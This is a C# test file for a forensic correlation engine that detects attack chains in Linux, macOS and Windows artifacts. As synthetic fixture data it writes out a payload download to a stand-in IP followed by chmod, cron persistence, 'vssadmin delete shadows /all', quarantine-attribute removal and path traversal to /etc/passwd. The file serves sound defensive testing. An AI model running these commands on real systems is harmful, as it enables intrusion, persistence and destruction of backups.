using System.Text.Json;
using ForenSight.Core;
using ForenSight.Modules.Analyzers;
using ForenSight.Modules.Common;
using ForenSight.Modules.Linux;
using ForenSight.Tests.ForensicIntegrity;
using Xunit;
using static ForenSight.Tests.Functional.CorrelationKit;

namespace ForenSight.Tests.Functional;

/// <summary>P5 / W2 test-engineer additions: negatives, section 1b traps, hostile normaliser input, window boundaries, collector integrity, replay. Synthetic facts only.</summary>
public sealed class CorrelationP5W2ExtraTests
{
    private const string Raj = Dom + "-1001", Bob = Dom + "-1002";
    private static readonly DateTime T0 = new(2026, 10, 2, 9, 0, 0, DateTimeKind.Utc);
    private static string T(int min) => T0.AddMinutes(min).ToString("yyyy-MM-ddTHH:mm:ssZ");
    private static string L(int min) => T0.AddMinutes(min).ToString("yyyy-MM-ddTHH:mm:ss.fffffffzzz");
    private const string FpA = "SHA256:JkZsq3Xn0Ry4mUP6T3x9yFh2uVbEoQKLw1aCdNzS8gE";

    private static Fact Lx(string sub, params (string K, string V)[] f) => Mod("linux.artifacts", sub, f);
    private static Fact One(IEnumerable<Fact> facts, string rule) => Assert.Single(Findings(Run(facts), rule));
    private static void None(IEnumerable<Fact> facts, string rule) => Assert.Empty(Findings(Run(facts), rule));

    private static Fact Sudo(int min, string user = "raj", string uid = "1000") =>
        Lx("Auth / Logons (journald)", ("event_type", "sudo"), ("user", user), ("detail", "/usr/bin/id"), ("elevated_to", "root"), ("process", "sudo"), ("uid", uid), ("timestamp_utc", L(min)), ("raw_line", $"{user} : USER=root ; COMMAND=/usr/bin/id"));
    private static Fact SshIn(int min, string? fp = null, string? user = "raj", string uid = "0") =>
        Lx("Auth / Logons (journald)", new[] { ("event_type", "login_success"), ("user", user!), ("remote", "198.51.100.7:50001"), ("detail", "publickey"), ("process", "sshd-session"), ("uid", uid), ("timestamp_utc", L(min)) }
            .Concat(fp is null ? Array.Empty<(string, string)>() : new[] { ("fingerprint_sha256", fp) }).ToArray());
    private static Fact AuthKey(string fp, string mtime) =>
        Lx("SSH Keys/Trust", ("artifact", "authorized_keys"), ("key_type", "ssh-ed25519"), ("fingerprint_sha256", fp), ("source_file", "/home/raj/.ssh/authorized_keys"), ("file_modified_utc", mtime));
    private static Fact Xdg(string exec, string user = "raj") => Lx("Persistence (XDG autostart)", ("name", "Updater"), ("exec", exec), ("autostart_enabled", "true"), ("source_file", $"/home/{user}/.config/autostart/u.desktop"));
    private static Fact Hist(string cmd, int? min = null) =>
        Lx("Shell Command History", new[] { ("shell", "bash"), ("sequence", "1"), ("command", cmd), ("source_file", "/home/raj/.bash_history") }.Concat(min is null ? Array.Empty<(string, string)>() : new[] { ("timestamp_utc", L(min.Value)) }).ToArray());
    private static Fact Flag(string path, Severity sev = Severity.High) => Finding("analyzers.keywordhash", "Hash Match", sev, ("path", path), ("matchedValue", "ab12"));
    private static Fact Torrent(string save, string up = "100") => Mod("crossplatform.filecategory", "P2P Apps", ("record_type", "torrent activity"), ("save_path", save), ("torrent_name", "x.iso"), ("bytes_uploaded", up));
    private static Fact CloudRoot(string root) => Mod("crossplatform.filecategory", "Cloud-Sync", ("record_type", "installed item"), ("app", "Dropbox"), ("path", root));
    private static Fact Evented(string sub, string id, int min, params (string, string)[] f) => Evt(sub, id, T(min), f);
    private static Fact Enabled(int min, string by = Raj) => Evented("Account Changes", "4722", min, ("data_TargetSid", Bob), ("data_TargetUserName", "bob"), ("data_SubjectUserSid", by));
    private static Fact SignIn(int min) => Evented("Logon Events", "4624", min, ("data_TargetUserSid", Bob), ("data_TargetUserName", "bob"), ("data_LogonType", "2"));

    // ---- section 1b traps -------------------------------------------------------------------------------------

    [Fact]
    public void Journald_uid_zero_on_a_login_never_becomes_the_account()
    {
        var all = Run(new[] { SshIn(0, uid: "0"), SshIn(1, uid: "0", user: null) });
        var act = Activity(all);
        Assert.Contains(act, a => a.Fields["account"] == "raj");
        Assert.DoesNotContain(act, a => a.Fields["account"] is "root" or "0");
    }

    [Fact]
    public void An_auditd_login_with_an_unset_auid_still_projects_under_the_resolved_user()
    {
        var login = Lx("Audit Log (auditd)", ("event_type", "login"), ("user_account", "raj"), ("login_uid", "4294967295"), ("uid", "0"), ("timestamp_utc", L(0)), ("outcome", "Success"));
        var all = Run(new[] { login });
        Assert.Equal("1", Coverage(all).Fields["dated_acts_counted"]);
        Assert.Contains(Activity(all), a => a.Fields["account"] == "raj");
    }

    [Fact]
    public void An_auditd_row_with_no_resolved_user_does_not_borrow_the_login_uid_or_uid_as_an_account()
    {
        var elev = Lx("Audit Log (auditd)", ("event_type", "elevation"), ("login_uid", "1000"), ("uid", "0"), ("executable", "/usr/bin/sudo"), ("command_line", "sudo id"), ("timestamp_utc", L(0)));
        var all = Run(new[] { elev });
        Assert.DoesNotContain(Activity(all), a => a.Fields["account"] is "1000" or "0" or "root");
    }

    [Fact]
    public void A_sudo_row_keeps_its_human_actor_whatever_the_writer_uid()
    {
        foreach (var uid in new[] { "0", "1000", "4294967295", "" })
            Assert.Contains(Activity(Run(new[] { Sudo(0, uid: uid) })), a => a.Fields["account"] == "raj");
    }

    // ---- negatives: ordering, stamped anchors, common-kind account links ---------------------------------------

    [Fact]
    public void Acctrevive_a_sign_in_before_the_enable_is_no_finding_and_an_old_sign_in_never_pairs_forward()
    {
        None(new[] { SignIn(-5), Enabled(0) }, "COR-ACCTREVIVE-01");
    }

    [Fact]
    public void Acctrevive_creation_guard_only_covers_the_ten_minute_window()
    {
        var created = (int back) => Evented("Account Changes", "4720", back, ("data_TargetSid", Bob), ("data_TargetUserName", "bob"), ("data_SubjectUserSid", Raj));
        None(new[] { created(-9), Enabled(0), SignIn(30) }, "COR-ACCTREVIVE-01");
        One(new[] { created(-11), Enabled(0), SignIn(30) }, "COR-ACCTREVIVE-01");
    }

    [Fact]
    public void A_noise_stamped_anchor_never_starts_any_w2_playbook()
    {
        None(new[] { Stamp(Hist("curl -o /tmp/p.sh http://203.0.113.9/p.sh")), Hist("chmod +x /tmp/p.sh") }, "COR-SHELLDLRUN-01");
        None(new[] { Stamp(AuthKey(FpA, L(-5))), SshIn(10, FpA) }, "COR-SSHKEY-01");
        None(new[] { CloudRoot("/home/raj/Dropbox"), Stamp(Flag("/home/raj/Dropbox/a.txt")) }, "COR-CLOUDHIT-01");
        None(new[] { Stamp(Evented("Process Execution", "4688", 0, ("data_ParentProcessName", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"), ("data_NewProcessName", @"C:\Windows\System32\cmd.exe"), ("data_SubjectUserSid", Raj), ("data_CommandLine", "cmd"))) }, "COR-DOCPROG-01");
        None(new[] { Stamp(Evented("Process Execution", "4688", 0, ("data_NewProcessName", @"C:\Windows\System32\vssadmin.exe"), ("data_SubjectUserSid", Raj), ("data_CommandLine", "vssadmin delete shadows /all"))) }, "COR-VSSDEL-01");
        None(new[] { Stamp(Enabled(0)), SignIn(30) }, "COR-ACCTREVIVE-01");
        None(new[] { Stamp(Hist("xattr -dr com.apple.quarantine /Users/raj/Downloads/Foo.app", 0)), Mod("macos.artifacts", "App Usage", ("app", "Foo"), ("start_utc", L(5))) }, "COR-GATEKEEPER-01");
    }

    [Fact]
    public void An_account_alone_never_links_two_common_kinds()
    {
        var facts = new[] { SshIn(0), Hist("ls -la", 1), Sudo(2, user: "raj"), Lx("Recent Files (XBEL)", ("href", "file:///home/raj/a.png"), ("visited_utc", L(3)), ("source_file", "/home/raj/.local/share/recently-used.xbel")) };
        Assert.DoesNotContain(Findings(Run(facts)), f => Steps(f).Skip(1).Any(s => s.GetProperty("link_type").GetString() == "sidebyside"));
    }

    // ---- prefix / traversal traps -----------------------------------------------------------------------------

    [Fact]
    public void A_sibling_folder_sharing_a_text_prefix_or_escaping_by_dotdot_is_not_inside_a_sync_or_save_folder()
    {
        None(new[] { CloudRoot("/home/raj/Dropbox"), Flag("/home/raj/DropboxOld/a.txt") }, "COR-CLOUDHIT-01");
        None(new[] { CloudRoot("/home/raj/Dropbox"), Flag("/home/raj/Dropbox/../secret.txt") }, "COR-CLOUDHIT-01");
        None(new[] { Torrent("/home/raj/Downloads/torrents"), Flag("/home/raj/Downloads/torrents/../case.rar") }, "COR-P2PSHARE-01");
        One(new[] { CloudRoot("/home/raj/Dropbox"), Flag("/home/raj/Dropbox/x/../a.txt") }, "COR-CLOUDHIT-01");
    }

    [Fact]
    public void P2pshare_any_positive_upload_count_arms_it_and_zero_or_junk_does_not()
    {
        One(new[] { Torrent("/home/raj/t", up: "1"), Flag("/home/raj/t/x.iso") }, "COR-P2PSHARE-01");
        None(new[] { Torrent("/home/raj/t", up: "0"), Flag("/home/raj/t/x.iso") }, "COR-P2PSHARE-01");
        None(new[] { Torrent("/home/raj/t", up: "n/a"), Flag("/home/raj/t/x.iso") }, "COR-P2PSHARE-01");
        None(new[] { Torrent("/home/raj/t", up: "-5"), Flag("/home/raj/t/x.iso") }, "COR-P2PSHARE-01");
        None(new[] { Torrent("/home/raj/t", up: ""), Flag("/home/raj/t/x.iso") }, "COR-P2PSHARE-01");
    }

    // ---- COR-SSHKEY-01 window ---------------------------------------------------------------------------------

    [Theory]
    [InlineData(0, true)]                    // key changed at the sign-in instant
    [InlineData(-1, true)]
    [InlineData(-43200, true)]               // exactly 30 days before
    [InlineData(-43201, false)]              // one minute past the window
    [InlineData(1, false)]                   // changed after the sign-in
    public void Sshkey_window_boundaries(int keyMinutesFromSignIn, bool fires)
    {
        var facts = new[] { AuthKey(FpA, L(10 + keyMinutesFromSignIn)), SshIn(10, FpA) };
        Assert.Equal(fires ? 1 : 0, Findings(Run(facts), "COR-SSHKEY-01").Count);
    }

    [Fact]
    public void Sshkey_accepts_the_round_trip_file_time_the_collector_writes_and_a_garbage_time_never_fires()
    {
        One(new[] { AuthKey(FpA, T0.AddMinutes(-5).ToString("O")), SshIn(10, FpA) }, "COR-SSHKEY-01");
        None(new[] { AuthKey(FpA, "not-a-date"), SshIn(10, FpA) }, "COR-SSHKEY-01");
    }

    [Fact]
    public void Sshkey_a_second_key_entry_with_another_fingerprint_does_not_borrow_the_sign_in()
    {
        var other = "SHA256:Zk1sq3Xn0Ry4mUP6T3x9yFh2uVbEoQKLw1aCdNzS8gE";
        None(new[] { AuthKey(other, L(-5)), SshIn(10, FpA) }, "COR-SSHKEY-01");
    }

    // ---- COR-ROOTCRON-01 --------------------------------------------------------------------------------------

    [Fact]
    public void Rootcron_a_su_session_for_a_non_root_target_does_not_link()
    {
        var su = Lx("Auth / Logons (journald)", ("event_type", "session_opened"), ("user", "postgres"), ("process", "su"), ("timestamp_utc", L(5)), ("raw_line", "session opened for user postgres(uid=26) by raj(uid=1000)"));
        None(new[] { Xdg("/tmp/.h"), su }, "COR-ROOTCRON-01");
    }

    [Fact]
    public void Rootcron_a_persistence_entry_in_a_system_folder_never_fires_even_with_a_root_jump()
    {
        None(new[] { Xdg("/usr/bin/true"), Sudo(5) }, "COR-ROOTCRON-01");
        None(new[] { Xdg("/opt/vendor/agent"), Sudo(5) }, "COR-ROOTCRON-01");
    }

    // ---- COR-DOCPROG-01 parent tagging ------------------------------------------------------------------------

    private static Fact Proc(string parent, string child) =>
        Evented("Process Execution", "4688", 0, ("data_ParentProcessName", parent), ("data_NewProcessName", child), ("data_SubjectUserSid", Raj), ("data_CommandLine", child));

    [Theory]
    [InlineData(@"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE", @"C:\Windows\System32\wscript.exe", true)]
    [InlineData(@"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", @"C:\Windows\System32\mshta.exe", true)]
    [InlineData(@"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", @"C:\Windows\System32\cscript.exe", true)]
    [InlineData(@"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", @"C:\Windows\System32\notepad.exe", false)]
    [InlineData(@"C:\Users\raj\Downloads\WINWORD.EXE.txt", @"C:\Windows\System32\cmd.exe", false)]
    [InlineData(@"C:\Tools\notword.exe", @"C:\Windows\System32\cmd.exe", false)]
    public void Docprog_parent_and_child_tagging(string parent, string child, bool fires) =>
        Assert.Equal(fires ? 1 : 0, Findings(Run(new[] { Proc(parent, child) }), "COR-DOCPROG-01").Count);

    // ---- normalisers: edge and hostile input ------------------------------------------------------------------

    private static readonly string[] Hostile =
    {
        "", " ", "\0", "\u0001\u0002/\u0007", new string('a', 100_000), "/" + new string('a', 100_000), string.Concat(Enumerable.Repeat("/..", 5000)), "../../../../etc/passwd",
        "file://", "file:///", "file://host", "file:///%", "file:///%zz", "file:///%00", "file:///%2e%2e/%2e%2e/etc/passwd", "file:///" + new string('%', 5000), "FILE:///A%20B",
        "* * * * *", "@", "@reboot", "\t\t\t\t\t\t", "* * * * * root", "- - - - - x /tmp/a", "SHELL=\"\"", new string('*', 50_000) + " a b c d e f",
        "wget -O", "wget -O -", "wget --output-document=", "wget >", "curl -o", "curl > ", "wget -qO-", ">", ">>/tmp/a", "curl -s http://x >&2",
        "xattr", "xattr -d", "xattr -d com.apple.quarantine", "com.apple.quarantine xattr -dr ''", "xattr -dr com.apple.quarantine " + new string('/', 10000),
        "sha256:", "SHA256:" + new string('A', 43), "SHA256:" + new string('\0', 43), "SHA256:\u00e9" + new string('A', 42),
    };

    [Fact]
    public void No_normaliser_throws_on_hostile_input()
    {
        foreach (var s in Hostile)
        {
            Assert.Null(Record.Exception(() => JoinKeys.PathKey(s)));
            Assert.Null(Record.Exception(() => JoinKeys.FileUrlPath(s)));
            Assert.Null(Record.Exception(() => JoinKeys.CronCommand(s, true)));
            Assert.Null(Record.Exception(() => JoinKeys.CronCommand(s, false)));
            Assert.Null(Record.Exception(() => JoinKeys.CronUser(s, true)));
            Assert.Null(Record.Exception(() => JoinKeys.ShellPath(s)));
            Assert.Null(Record.Exception(() => JoinKeys.CommandTarget(s)));
            Assert.Null(Record.Exception(() => JoinKeys.QuarantineTarget(s)));
            Assert.Null(Record.Exception(() => JoinKeys.Fingerprint(s)));
            Assert.Null(Record.Exception(() => JoinKeys.SudoTarget(s, s)));
            Assert.Null(Record.Exception(() => JoinKeys.ParentDir(s)));
            Assert.Null(Record.Exception(() => JoinKeys.AppStem(s)));
        }
    }

    [Theory]
    [InlineData("file:///home/raj/a%2Fb", "/home/raj/a/b")]
    [InlineData("FILE:///home/raj/A.txt", "/home/raj/a.txt")]
    [InlineData("file:///home/raj/../etc/passwd", "/home/etc/passwd")]
    [InlineData("file://", null)]
    [InlineData("file://host", null)]
    public void FileUrlPath_edges(string raw, string? expected) => Assert.Equal(expected, JoinKeys.FileUrlPath(raw));

    [Fact]
    public void A_dotdot_run_never_escapes_above_the_root() =>
        Assert.DoesNotContain("..", JoinKeys.PathKey("/a/../../../../b") ?? "");

    [Fact]
    public void Fingerprint_is_case_tolerant_on_the_prefix_only()
    {
        const string body = "JkZsq3Xn0Ry4mUP6T3x9yFh2uVbEoQKLw1aCdNzS8gE";
        Assert.Equal("SHA256:" + body, JoinKeys.Fingerprint("sha256:" + body));
        Assert.Equal("SHA256:" + body, JoinKeys.Fingerprint("  SHA256:" + body + "  "));
        Assert.NotEqual(JoinKeys.Fingerprint("SHA256:" + body), JoinKeys.Fingerprint("SHA256:" + body.ToLowerInvariant()));
        Assert.Null(JoinKeys.Fingerprint("SHA256:" + body + "="));
    }

    [Theory]
    [InlineData("wget -O /tmp/a -q http://x", "/tmp/a")]
    [InlineData("wget -q -O /tmp/a http://x", "/tmp/a")]
    [InlineData("wget -c --output-document /tmp/a http://x", "/tmp/a")]
    [InlineData("wget -O /tmp/$X http://x", null)]
    [InlineData("wget -O /tmp/a http://x; rm /tmp/b", "/tmp/a")]
    [InlineData("curl -sL http://x -o /tmp/a", "/tmp/a")]
    [InlineData("curl http://x 2>/dev/null > /tmp/a", "/tmp/a")]
    public void CommandTarget_more_wget_and_curl_shapes(string cmd, string? expected) => Assert.Equal(expected, JoinKeys.CommandTarget(cmd));

    [Theory]
    [InlineData("/usr/bin/xattr -d com.apple.quarantine \"/Users/raj/Downloads/Foo.app/\"", "foo")]
    [InlineData("xattr -r -d com.apple.quarantine /Users/raj/Downloads/Foo.pkg", "foo")]
    [InlineData("ls | xattr -d com.apple.quarantine /x/Foo.app", null)]   // xattr not within the first two tokens
    [InlineData("xattr --help com.apple.quarantine /x/Foo.app", null)]
    public void QuarantineTarget_more_shapes(string cmd, string? expected) => Assert.Equal(expected, JoinKeys.QuarantineTarget(cmd));

    [Theory]
    [InlineData("*/5 * * * * /usr/bin/foo", false, "/usr/bin/foo")]
    [InlineData("@daily /tmp/x", false, "/tmp/x")]
    [InlineData("@daily root /tmp/x", true, "/tmp/x")]
    [InlineData("0 0 * * * root", true, null)]
    [InlineData("MAILTO=root", false, null)]
    [InlineData("PATH=/usr/bin:/bin", true, null)]
    [InlineData("# 0 0 * * * /tmp/x", false, null)]
    public void CronCommand_more_shapes(string entry, bool user, string? expected) => Assert.Equal(expected, JoinKeys.CronCommand(entry, user));

    [Fact]
    public void PathKey_private_fold_does_not_swallow_lookalikes()
    {
        Assert.Equal("/privateer/tmp/x", JoinKeys.MacAlias(JoinKeys.PathKey("/privateer/tmp/x")));
        Assert.Equal("/private", JoinKeys.MacAlias(JoinKeys.PathKey("/private")));
        Assert.Equal("/tmp", JoinKeys.MacAlias(JoinKeys.PathKey("/private/tmp")));
        Assert.Equal("/var/x", JoinKeys.MacAlias(JoinKeys.PathKey("/PRIVATE/VAR/x")));
        Assert.Equal("/private/varnish/x", JoinKeys.MacAlias(JoinKeys.PathKey("/private/varnish/x")));
        Assert.Equal("/private/tmpx/y", JoinKeys.MacAlias(JoinKeys.PathKey("/private/tmpx/y")));
        Assert.Equal("/tmp/x", JoinKeys.MacAlias(JoinKeys.PathKey("/private/tmp/../tmp/x")));
    }

    // ---- standing properties over the W2 chains ---------------------------------------------------------------

    private static readonly string[] Banned = { "suggests", "indicates", "consistent with", "supports", "malicious", "suspect", "possessed", "exfiltrated", "deliberately", "because", "in order to" };
    private static readonly string[] W2Rules =
    {
        "COR-ROOTCRON-01", "COR-SHELLDLRUN-01", "COR-SSHKEY-01", "COR-P2PSHARE-01", "COR-CLOUDHIT-01", "COR-ARCHIVESTAGE-01", "COR-BROWSERWIPE-01",
        "COR-GATEKEEPER-01", "COR-WALLET-01", "COR-DOCPROG-01", "COR-VSSDEL-01", "COR-ACCTREVIVE-01", "COR-EXPLICITCRED-01", "COR-HIDDENVM-01",
    };

    [Fact]
    public void Every_w2_playbook_is_registered_has_an_other_explanation_and_no_banned_word_anywhere()
    {
        foreach (var id in W2Rules)
        {
            var pb = CorrelationTable.Playbooks.SingleOrDefault(p => p.Id == id);
            Assert.True(pb is not null, id + " not registered");
            Assert.NotEmpty(pb!.OtherExplanations);
            var strings = new List<string> { pb.Name };
            strings.AddRange(pb.OtherExplanations); strings.AddRange(pb.Steps.Select(s => s.Name));
            if (pb.Note is { } n) strings.Add(n);
            foreach (var s in strings) foreach (var w in Banned) Assert.False(s.Contains(w, StringComparison.OrdinalIgnoreCase), $"{id}: banned '{w}' in: {s}");
        }
        Assert.Equal(CorrelationTable.Playbooks.Length, CorrelationTable.Playbooks.Select(p => p.Id).Distinct().Count());
    }

    [Fact]
    public void Every_briefs_key_is_projected_or_not_an_act_and_none_is_deferred()
    {
        var path = Path.Combine(RepoRoot(), "src", "report-template", "src", "modules", "sub-artifact-briefs.json");
        using var doc = JsonDocument.Parse(File.ReadAllText(path));
        Assert.Empty(CorrelationTable.Deferred);
        foreach (var key in doc.RootElement.EnumerateObject().Select(p => p.Name))
            Assert.NotEqual(CorrelationTable.Coverage.Deferred, CorrelationTable.StatusOf(key.Contains("::") ? key.Split("::")[^1].Trim() : key));
    }

    [Fact]
    public void Fully_hostile_values_inside_facts_never_crash_the_engine()
    {
        var facts = new List<Fact>();
        foreach (var s in Hostile.Take(40))
        {
            facts.Add(Hist(s, 0)); facts.Add(Xdg(s)); facts.Add(AuthKey(s, s)); facts.Add(SshIn(1, s, s));
            facts.Add(Lx("Recent Files (XBEL)", ("href", s), ("visited_utc", L(2)), ("source_file", s)));
            facts.Add(Lx("Persistence (cron)", ("source_kind", "cron_d"), ("owner", s), ("has_embedded_user_field", "True"), ("entry", s), ("source_file", s)));
            facts.Add(Torrent(s)); facts.Add(CloudRoot(s)); facts.Add(Flag(s));
        }
        Assert.Null(Record.Exception(() => Run(facts)));
    }

    [Fact]
    public void Shuffled_w2_scenario_with_hostile_noise_is_byte_identical()
    {
        List<Fact> Build() => new()
        {
            Xdg("/tmp/.h"), Sudo(5), Hist("curl -o /tmp/p.sh http://203.0.113.9/p.sh"), Hist("chmod +x /tmp/p.sh"), Lx("Persistence (cron)", ("source_kind", "user_crontab"), ("owner", "raj"), ("has_embedded_user_field", "False"), ("entry", "*/5 * * * * /tmp/p.sh"), ("source_file", "/var/spool/cron/crontabs/raj")),
            AuthKey(FpA, L(-5)), SshIn(10, FpA), Torrent("/home/raj/t"), Flag("/home/raj/t/x.iso"), Enabled(0), SignIn(30), Hist("\0\u0001 ../..//"), Xdg(new string('x', 5000)),
        };
        var baseline = Dump(Run(Build())); var refs = RefsDump(Run(Build()));
        for (var seed = 1; seed <= 4; seed++) { Assert.Equal(baseline, Dump(Run(Shuffled(Build(), seed)))); Assert.Equal(refs, RefsDump(Run(Shuffled(Build(), seed)))); }
    }

    [Fact]
    public void Playbooks_off_still_surfaces_each_w2_chain_member()
    {
        var facts = new List<Fact> { Xdg("/tmp/.h"), Sudo(5), Hist("curl -o /tmp/p.sh http://203.0.113.9/p.sh"), Hist("chmod +x /tmp/p.sh"), Torrent("/home/raj/t"), Flag("/home/raj/t/x.iso"), CloudRoot("/home/raj/Dropbox"), Flag("/home/raj/Dropbox/a.txt") };
        var off = Run(facts, new FootprintLog(), "/nonexistent-sidecar", playbooksOff: true);
        Assert.DoesNotContain(Findings(off), f => W2Rules.Contains(f.Fields["rule_id"]));
        Assert.NotEmpty(Findings(off));
        var on = Run(facts);
        Assert.NotEmpty(Findings(on, "COR-P2PSHARE-01"));
    }

    // ---- LinuxSshCollector: file_modified_utc and forensic integrity ------------------------------------------

    private static Dictionary<string, (long Len, long Mtime)> Tree(string root) =>
        Directory.EnumerateFileSystemEntries(root, "*", SearchOption.AllDirectories).OrderBy(p => p, StringComparer.Ordinal)
            .ToDictionary(p => p, p => (File.Exists(p) ? new FileInfo(p).Length : -1L, new FileInfo(p).LastWriteTimeUtc.Ticks));

    [Fact]
    public void Authorized_keys_collection_stamps_the_file_time_changes_nothing_and_writes_nothing()
    {
        using var tmp = new TempDirectory();
        var home = Path.Combine(tmp.Path, "home", "raj"); var ssh = Path.Combine(home, ".ssh"); var outDir = Path.Combine(tmp.Path, "out");
        Directory.CreateDirectory(ssh); Directory.CreateDirectory(outDir);
        var ak = Path.Combine(ssh, "authorized_keys");
        File.WriteAllText(ak, "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGVyZWRlZGVyZWRlZGVyZWRlZGVyZWRlZGVyZWRlZGVy me@host\n");
        var stamp = new DateTime(2026, 9, 1, 12, 0, 0, DateTimeKind.Utc);
        File.SetLastWriteTimeUtc(ak, stamp);
        var beforeTree = Tree(home); var beforeStat = FileStat.Capture(ak);
        var ctx = new CollectionContext { TargetPath = "/", OutputDirectory = outDir, Progress = new ProgressBroadcaster(), Footprint = new FootprintLog(), HostOs = HostOs.Linux, HomeDirectoryOverride = home };

        var facts = LinuxSshCollector.Collect("integrity.ssh", ctx);

        var key = Assert.Single(facts, f => f.Fields["artifact"] == "authorized_keys");
        Assert.Equal(stamp, DateTime.Parse(key.Fields["file_modified_utc"]!, null, System.Globalization.DateTimeStyles.RoundtripKind).ToUniversalTime());
        Assert.Equal(beforeTree, Tree(home));
        Assert.Equal(beforeStat, FileStat.Capture(ak));
        Assert.Empty(Directory.EnumerateFileSystemEntries(outDir));
    }

    [Fact]
    public void An_unreadable_or_epoch_zero_key_file_time_is_left_out_rather_than_invented()
    {
        using var tmp = new TempDirectory();
        var home = Path.Combine(tmp.Path, "h"); var ssh = Path.Combine(home, ".ssh");
        Directory.CreateDirectory(ssh);
        var ak = Path.Combine(ssh, "authorized_keys");
        File.WriteAllText(ak, "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGVyZWRlZGVyZWRlZGVyZWRlZGVyZWRlZGVyZWRlZGVy me@host\n");
        File.SetLastWriteTimeUtc(ak, new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc));
        var ctx = new CollectionContext { TargetPath = "/", OutputDirectory = tmp.Path, Progress = new ProgressBroadcaster(), Footprint = new FootprintLog(), HostOs = HostOs.Linux, HomeDirectoryOverride = home };
        var key = Assert.Single(LinuxSshCollector.Collect("integrity.ssh", ctx), f => f.Fields["artifact"] == "authorized_keys");
        Assert.Null(key.Fields["file_modified_utc"]);
    }

    // ---- replay over the real Linux capture -------------------------------------------------------------------

    private static string? LinuxCapture()
    {
        var p = Path.Combine(RepoRoot(), "vm-results", "linux", "verify", "full-forensic-sweep-20260920T181215Z", "facts.json");
        return File.Exists(p) ? p : null;
    }

    [Fact]
    public void Real_linux_capture_replays_with_no_unknown_subartifact_and_no_unexplained_high()
    {
        if (LinuxCapture() is not { } path) return;   // capture is gitignored: skip cleanly when absent
        var facts = CorrelationReplayTests.Load(path).Where(f => f.ModuleId != Corr).ToList();
        var all = Run(facts);
        var found = Findings(all);
        Assert.DoesNotContain(found, f => f.Severity is Severity.CriticalFde or Severity.CriticalIoc);
        Assert.Equal("", Coverage(all).Fields["unknown_subartifacts"]);
        Assert.Equal("0", Coverage(all).Fields["subartifacts_deferred_w2"]);
        // seeded /tmp/.systemd-helper chain is the one explained High
        var highs = found.Where(f => f.Severity == Severity.High && !f.Fields["title"]!.Contains(".systemd-helper")).Select(            f => f.Fields["rule_id"] + " :: " + f.Fields["title"]).ToList();
        Assert.True(highs.Count == 0, "High finding(s) on the Linux capture: " + string.Join(" | ", highs));
    }
}
